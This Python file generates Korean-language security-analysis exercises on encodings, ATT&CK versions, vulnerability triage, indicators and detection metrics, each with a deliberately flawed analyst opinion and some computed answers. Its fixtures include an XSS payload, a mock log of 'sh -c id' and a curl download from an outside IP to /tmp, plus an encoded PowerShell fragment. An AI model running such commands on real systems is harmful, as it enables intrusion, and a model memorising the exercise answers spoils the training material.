"""Tenth practical batch: common topics C09-C15 (encodings, frameworks, vulnerabilities, indicators, detection quality)."""
import json
from datetime import datetime, timedelta

T="\n".join

def escapes():
    body=r'{"path":"C:\\temp\\new.txt","name":"O\u0027Brien"}'
    outer=json.dumps({"time":"14:02:11","raw":body})
    return T(["[수집기가 저장한 로그 한 줄. 앱이 만든 JSON을 다시 JSON의 문자열로 넣음]",outer,"","[분석가의 검색]",r"검색 1  raw에서 C:\temp\new.txt  → 0건",r"검색 2  raw에서 O'Brien          → 0건",r"검색 3  raw를 한 번 풀어 만든 필드 path에서 C:\temp\new.txt → 1건","","[게시판 화면 세 곳. DB에 저장된 댓글은 모두 <script>alert(1)</script>]","p1 회원 화면      HTML 소스  &lt;script&gt;alert(1)&lt;/script&gt;","p2 관리자 화면    HTML 소스  <script>alert(1)</script>","p3 메일 알림      HTML 소스  &amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;","","[분석가 의견]","\"검색 1과 2가 0건이므로 그런 파일과 이름은 없습니다. DB와 로그에 <script>가 있으므로 세 화면 모두에서 실행됐습니다.\""]),dict(line=outer,path="C:\\temp\\new.txt",name="O'Brien")

NAMES=[bytes.fromhex("B1E8C3B6BCF6"),bytes.fromhex("B9DAC3B6BCF6")]
def lossy():
    a,b=NAMES
    r=a.decode("utf-8","replace").encode()
    latin=a.decode("latin-1").encode()
    show=lambda x:x.hex(" ").upper()
    return T(["[같은 이름을 담은 세 저장소의 바이트. 원본 시스템은 EUC-KR로 "+show(a)+"를 보냄]","s1 SIEM        "+show(r),"s2 파일 보관함  "+show(a)+"      (조회 화면을 UTF-8로 열어 깨져 보임)","s3 백업 DB      "+show(latin),"","[경위]","s1  수집기가 UTF-8로 읽고, 읽을 수 없는 바이트를 U+FFFD로 바꿔 저장","s3  EUC-KR 바이트를 Latin-1로 잘못 읽어 UTF-8로 저장","","[자료]","- s1에는 다른 직원의 이름도 같은 방식으로 저장돼 있음. 원래 바이트 "+show(b)+" → "+show(b.decode("utf-8","replace").encode()),"- 원본 시스템의 로그는 30일 보관. 문제는 12일 전부터 어제까지 발생","- s1의 이름은 권한 회수 대상자를 고르는 데 쓰임","","[담당자 의견]","\"세 곳 모두 깨져 보이니 EUC-KR로 다시 변환하면 복구됩니다. s1에서 같은 모양으로 깨진 이름은 같은 사람입니다.\""]),dict(name=a.decode("euc-kr"),other=b.decode("euc-kr"),s1=r.hex(),s3=latin)

LAST=dict(edr_off=9,log_clear=5,masq=16,obf=12)
NOW=dict(edr_off=6,log_clear=4,masq=11,obf=18)
def attack_versions():
    return T(["[같은 회사의 연간 보고서]","작년  ATT&CK v17 기준. 전술 Defense Evasion(TA0005) 42건","올해  ATT&CK v20 기준. Defense Evasion 0건, Stealth(TA0005) 27건, Defense Impairment(TA0112) 8건, 분류 안 됨 4건","","[두 해의 원자료를 행동 이름으로 다시 센 표]","행동                              작년    올해",f"보안 프로그램을 끔                  {LAST['edr_off']}       {NOW['edr_off']}",f"이벤트 로그를 지움                  {LAST['log_clear']}       {NOW['log_clear']}",f"정상 파일처럼 꾸밈                 {LAST['masq']}      {NOW['masq']}",f"명령을 알아보기 어렵게 만듦          {LAST['obf']}      {NOW['obf']}","","[자료]","- v19부터 TA0005의 이름이 Stealth로 바뀌고 보안 도구를 끄거나 변조하는 행동 등은 새 전술 TA0112로 나뉨","- 올해 7월에 PowerShell 로그 수집을 단말 600대에서 1,500대로 늘림. 명령을 알아보기 어렵게 만드는 행동은 주로 이 로그로 찾음","","[보고서 초안]","\"방어 회피 전술이 42건에서 0건으로 사라졌습니다. 방어 투자의 효과입니다.\""]),dict(last=sum(LAST.values()),now=sum(NOW.values()))

def vuln_states():
    return T(["[같은 원격 코드 실행 취약점 V를 확인한 네 서버. 공격 경로는 POST /upload/parse]","","S1  버전 취약   웹 로그 90일 보관. /upload/parse 요청 0건. 프로세스 감시 정상. 인터넷에 노출","S2  버전 패치됨(12/10). /upload/parse 요청 214건, 모두 12/15 이후이고 400. 감시 정상","S3  버전 취약   12/20 03:11:02 POST /upload/parse 200","              12/20 03:11:02 java → sh -c id","              12/20 03:11:09 java → curl -o /tmp/.a 203.0.113.61/a   (실행 결과 200)","              12/20 03:12 이후 203.0.113.61:443으로 60초마다 연결","S4  버전 패치됨(12/21). 12/19 22:40:10 POST /upload/parse 200","              프로세스 감시는 12/20에 설치. 12/22부터 매일 04:00에 /var/tmp/.u 실행","","[운영자의 정리]","\"S2가 214건으로 가장 심하게 공격받았으니 먼저 봅니다. S3은 오늘 패치하면 끝나고, S4는 이미 패치했으니 안전합니다. S1은 공격이 없으니 다음 분기에 패치합니다.\""]),{}

INST=[("e1","2.4.5","Linux","on","인터넷"),("e2","2.4.5","Linux","off","내부"),("e3","2.3.9","Linux","on","인터넷"),("e4","2.4.10","Linux","on","인터넷"),("e5","2.4.5-3distro8","Linux","on","인터넷"),("e6","2.4.2","Windows","on","내부"),("e7","2.3.11","Linux","on","내부"),("e8","2.1.0","Linux","on","내부")]
def vulnerable(v,os_,remote):
    n=tuple(map(int,v.split("-")[0].split(".")))
    return os_=="Linux" and remote=="on" and (2,0,0)<=n<(2,4,6) and not (n[:2]==(2,3) and n>=(2,3,9)) and "distro8" not in v
def versions():
    return T(["[공지]","제품 Q 2.0 이상 2.4.6 미만에서 원격 관리 기능(remote=on)이 켜져 있고 Linux에서 실행될 때 인증 우회. 2.4.6과 2.3.9에서 수정","2.3 계열은 2.3.9 이후 버전도 수정됨. 2.1과 2.2 계열은 수정 버전이 나오지 않음","","[자산 목록]","id  버전             운영체제   remote  위치",*[f"{i}  {v:<15}  {o:<8}  {r:<4}    {w}" for i,v,o,r,w in INST],"","[배포판 공지]","배포판 Demo Linux: \"패키지 2.4.5-3distro8에 이 취약점의 수정을 적용함\"","","[점검 프로그램의 결과]","버전 글자를 앞에서부터 비교해 \"2.4.6\"보다 작으면 취약으로 표시. 취약 8대: e1~e8","","[자료]","- e2의 remote는 설정 파일의 기본값. 장애 때 운영자가 잠시 켜는 일이 있음"]),dict(vuln=[i for i,v,o,r,_ in INST if vulnerable(v,o,r)])

def reach():
    return T(["[내부 문서 서버 DOC 10.5.0.20:8080. 인증 없이 명령을 실행할 수 있는 취약점이 있음]","","[방화벽 규칙. 위에서부터 먼저 맞는 규칙을 적용]","1  인터넷         → 10.5.0.0/24   any    차단","2  WEB 10.1.0.10  → 10.5.0.20     8080   허용  (문서 미리보기)","3  협력사 VPN 10.9.0.0/24 → 10.5.0.0/16  any  허용","4  직원 PC 10.2.0.0/16 → 10.5.0.20  8080   허용","5  개발망 10.7.0.0/24 → 10.5.0.20  22     허용","6  나머지 차단","","[WEB의 접근 로그 12/24]","09:12:40 203.0.113.33 GET /preview?url=https://docs.example.invalid/a.pdf   200  0.4초","09:15:02 203.0.113.33 GET /preview?url=http://10.5.0.20:8080/              200  0.1초","09:15:09 203.0.113.33 GET /preview?url=http://10.5.0.20:22/                504  5.0초","","[DOC의 접근 로그 12/24]","09:15:02 10.1.0.10 GET / 200","","[자료]","- 직원 PC 800대, 협력사 VPN 계정 35개","- WEB은 url의 주소를 확인하지 않고 GET으로 가져와 결과를 보여줌. 취약점은 POST 요청으로만 실행됨","","[운영자 의견]","\"인터넷에서 DOC로 가는 길은 1번 규칙이 막으므로 공격자는 도달할 수 없습니다. 패치는 급하지 않습니다.\""]),{}

def kev():
    return T(["[취약점 대기열 12/24]","id  대상과 상태                              CVSS  KEV                        우리 환경의 기록","v1  VPN 장비, 미패치, 인터넷에 노출           8.1   등재 12/20, 조치 기한 1/10   장비 로그는 7일만 보관. 이상 없음","v2  웹 서버, 12/23 공개, 미패치, 노출        9.8   미등재                      12/24 11:02 취약한 경로로 요청 뒤 새 관리자 계정 생성","v3  쓰지 않는 프린터 제품                     9.1   등재 12/18                  자산 목록과 네트워크 검색에 없음","v4  내부 통계 서버, 미패치                    9.9   미등재                      인증된 관리자만 접근. 기록 정상","v5  직원 PC의 문서 프로그램, 900대 미패치     7.8   등재 12/01, 조치 기한 12/22  기한 지남. 악성 문서 메일 3통 수신, 열람 여부 미확인","","[KEV 등재 기준 요약]","CVE 번호가 있고, 실제 악용의 믿을 만한 증거가 있으며, 분명한 조치 방법이 있음","","[담당자의 계획]","\"CVSS가 높은 순서로 v4, v2, v3, v1, v5를 처리합니다. v2와 v4는 KEV에 없으니 악용되지 않는 취약점입니다. KEV에 있는 v1은 우리가 공격받았다는 뜻입니다.\""]),{}

def reputation():
    return T(["[우리 기록]","11/03 10:22 PC-4   → 203.0.113.150:443  40KB   DNS: 10:22 blog.example.invalid → 203.0.113.150","12/17 14:05 PC-9   → 203.0.113.150:443  2.1KB  DNS 기록 없음(12/15~12/17 DNS 로그 장애)","12/19 09:31 PC-12  → 203.0.113.150:443  6.8KB  DNS: 09:31 login-hr.example.invalid → 203.0.113.150","12/21 16:40 PC-15  → 203.0.113.150:443  35KB   DNS: 16:40 blog.example.invalid → 203.0.113.150","","[평판 조회 12/24]","203.0.113.150  악성 점수 85/100, \"피싱 사이트 호스팅\", 최초 신고 12/18, 신고된 이름 login-hr.example.invalid","","[도메인 자료]","login-hr.example.invalid  등록 12/16   blog.example.invalid  등록 4년 전, 회사 거래처의 블로그","203.0.113.150은 웹 호스팅 업체의 공유 서버. 사이트 수백 개를 함께 운영","","[프록시 기록]","12/19 09:31 PC-12 POST https://login-hr.example.invalid/  본문 118바이트","","[관제원 의견]","\"네 대 모두 점수 85점의 악성 주소에 접속했으므로 감염입니다. 주소를 차단하고 네 대를 초기화하겠습니다.\""]),{}

def shared_ip():
    return T(["[같은 주소 198.51.100.25에서 온 세 사건]","사건 1  12/01 02:10~02:40  로그인 대입 3,200회. 헤더 X-Run: zx-9f31c-run. TLS 지문 t-77a1","사건 2  12/09 19:22        게시판 광고 글. 사용자 에이전트 최신 Chrome. TLS 지문 t-chrome","사건 3  12/20 04:05        취약점 공격. 헤더 X-Run: zx-9f31c-run. TLS 지문 t-77a1","","[다른 주소에서 찾은 기록]","사건 4  12/20 04:31  203.0.113.140  취약점 공격. 헤더 X-Run: zx-9f31c-run. TLS 지문 t-77a1","","[주소 정보]","198.51.100.25   이동통신사의 공유 주소. 하루 평균 정상 회원 4,000명이 로그인","203.0.113.140   서버 임대 업체의 주소. 정상 로그인 0건","","[조사 자료]","- t-chrome은 정상 회원의 62%에서도 나타남","- zx-9f31c-run과 t-77a1은 지난 90일의 다른 요청에서 나타난 적이 없음","- zx-9f31c-run은 12/10에 공개된 공격 도구의 기본값과 같음","","[담당자 의견]","\"사건 1, 2, 3은 주소가 같으니 같은 공격자이고 사건 4는 주소가 다르니 다른 공격자입니다. 198.51.100.25를 영구 차단하겠습니다.\""]),{}

LOG=[("09:00:00","lim","실패","A"),("09:02:00","lim","실패","A"),("09:04:30","lim","실패","A"),("09:05:10","kang","실패","A"),("09:06:00","kang","실패","A"),("09:08:00","lim","성공","A"),("09:10:00","woo","실패","B"),("09:12:30","woo","실패","C"),("09:14:50","woo","실패","D"),("09:19:55","woo","성공","E"),("09:20:00","song","실패","B"),("09:22:40","song","실패","B"),("09:25:01","song","실패","B"),("09:26:00","song","성공","B"),("09:30:00","han","실패","F"),("09:36:00","han","실패","F"),("09:42:00","han","실패","F"),("09:43:00","han","성공","F")]
def alerts(rows=LOG,window=300,after=300):
    t=lambda s:datetime.strptime(s,"%H:%M:%S");out=[];fails={}
    for when,u,r,_ in rows:
        if r=="실패":fails.setdefault(u,[]).append(t(when))
        else:
            f=fails.get(u,[])
            if any(f[i+2]-f[i]<=timedelta(seconds=window) and timedelta(0)<=t(when)-f[i+2]<=timedelta(seconds=after) for i in range(len(f)-2)):out.append((when,u))
            fails[u]=[]
    return out
def rule():
    return T(["[규칙]","같은 계정에서 5분(300초) 안에 로그인 실패가 3회 이상이고, 마지막 실패 뒤 5분 안에 성공하면 경보. 300초까지 포함. 성공하면 실패 횟수를 0으로 되돌림","","[인증 로그. 마지막 열은 출발지]",*[f"{w} {u:<5}{r}  {s}" for w,u,r,s in LOG],"","[자료]","- A는 lim과 kang이 함께 쓰는 지점의 공용 주소. lim은 그날 비밀번호를 바꾼 뒤 헷갈렸다고 답함","- B~E는 처음 보는 해외 주소. woo는 국내에 있음","- F는 han의 집 주소","","[관제원 의견]","\"경보는 lim 한 건이므로 침해된 계정은 lim입니다. 나머지 계정은 규칙에 걸리지 않았으니 정상입니다.\""]),dict(alerts=alerts())

def coverage():
    return T(["[공격 T: 가려진 PowerShell 명령 실행. 규칙은 명령줄에 인코딩 옵션이 있으면 경보]","","[단말 2,000대의 현황. 겹치지 않게 나눈 수]","본사    로그 보냄, 명령줄 기록 켜짐       900","본사    로그 보냄, 명령줄 기록 꺼짐       200","지사    로그 보냄, 명령줄 기록 켜짐       300","지사    로그 보냄, 명령줄 기록 꺼짐       300","전사    로그를 보내지 않음                300","","[SIEM]","규칙의 조회 범위  index=hq-endpoint (본사 자료만)","규칙의 조건       cmdline contains \"-enc\"","최근 이벤트의 필드  process.command_line = \"powershell.exe -EncodedCommand SQBF…\"","수집기 변경 기록  7월 24일 필드 이름을 cmdline에서 process.command_line으로 변경","이 규칙의 경보 수  1~7월 월평균 6건(대부분 관리 도구), 8~12월 0건","","[자료]","- 규칙 시험은 6월에 예시 로그를 붙여 넣어 1회 성공","- SIEM의 원본 보관 기간은 180일. 오늘은 12월 24일","","[보고서 초안]","\"공격 T의 탐지 규칙이 있으므로 전사 2,000대에서 탐지할 수 있습니다. 8월부터 경보가 없어 공격도 없었습니다.\""]),dict(ideal=1200,scoped=900,total=2000)

def metrics():
    from fractions import Fraction

    # Sample alerts uniformly without replacement. Each product has a finite queue.
    def expected(capacity, hits, false_alarms):
        total = hits + false_alarms
        return min(capacity, 5 * total) * Fraction(hits, total)

    first_win = next(k for k in range(1, 501)
                     if expected(k, 40, 60) > expected(k, 30, 5))
    return T([
        "[시험 기간 하루의 이벤트 10,000건을 사람이 모두 확인한 결과]",
        "제품 A   공격 50건 중 경보 40건   정상 9,950건 중 경보 60건",
        "제품 B   공격 50건 중 경보 30건   정상 9,950건 중 경보 5건",
        "제품 C   경보를 전혀 내지 않음", "", "[운영 조건]",
        "- 경보 한 건을 확인하는 데 15분. 분석가가 하루에 쓸 수 있는 시간은 12시간",
        "- 하루 이벤트 50,000건. 시험의 각 분류별 건수를 정확히 5배로 가정",
        "- 제품 하나만 운영. 당일 경보를 무작위 순서로 중복 없이 확인하고 이월하지 않음",
        "- 놓친 공격 한 건의 평균 피해 추정액은 정하지 못함", "", "[업체의 설명]",
        '"제품 A의 정확도는 99.3%입니다. 제품 B는 공격을 20건이나 놓치므로 제품 A가 모든 면에서 낫습니다."',
    ]), dict(acc=(40 + 9890)/10000, first_win=first_win,
             hours=Fraction(first_win, 4), tie=expected(first_win - 1, 40, 60))

def base_rate():
    n,a=1_000_000,100;tp=99;fp=round((n-a)*0.01)
    return T(["[장비의 성능. 공격의 99%에 경보, 정상의 1%에 경보]","","[적용 후보]","가  전사의 모든 이벤트    하루 1,000,000건, 실제 공격 100건","나  침해가 의심되는 서버  하루 1,000건, 실제 공격 100건","다  가의 경보를 두 번째 검사로 다시 확인. 두 번째 검사도 공격의 99%, 정상의 1%에 양성","","[두 번째 검사의 시험 기록]","첫 장비가 정상을 잘못 경보한 9,999건 가운데 두 번째 검사도 양성인 것 4,000건","두 검사 모두 같은 업체의 평판 목록을 사용함","","[분석팀]","경보 한 건 확인에 10분. 분석가 5명이 하루 40시간","","[업체의 설명]","\"탐지율 99%, 오경보율 1%이므로 경보가 나면 99% 확률로 공격입니다. 두 번째 검사까지 하면 99.99%입니다. 경보가 나면 바로 자동 차단하셔도 됩니다.\""]),dict(tp=tp,fp=fp,ppv=tp/(tp+fp),ppv_b=99/(99+9),ideal=98.01/(98.01+99.99),real=98.01/(98.01+4000))

def build():
    f={"C09-003":escapes,"C09-004":lossy,"C10-004":attack_versions,"C11-002":vuln_states,"C11-003":versions,"C11-004":reach,"C12-003":kev,"C13-002":reputation,"C13-003":shared_ip,"C14-002":rule,"C14-004":coverage,"C15-002":metrics,"C15-003":base_rate}
    return {"COM-"+k:v() for k,v in f.items()}
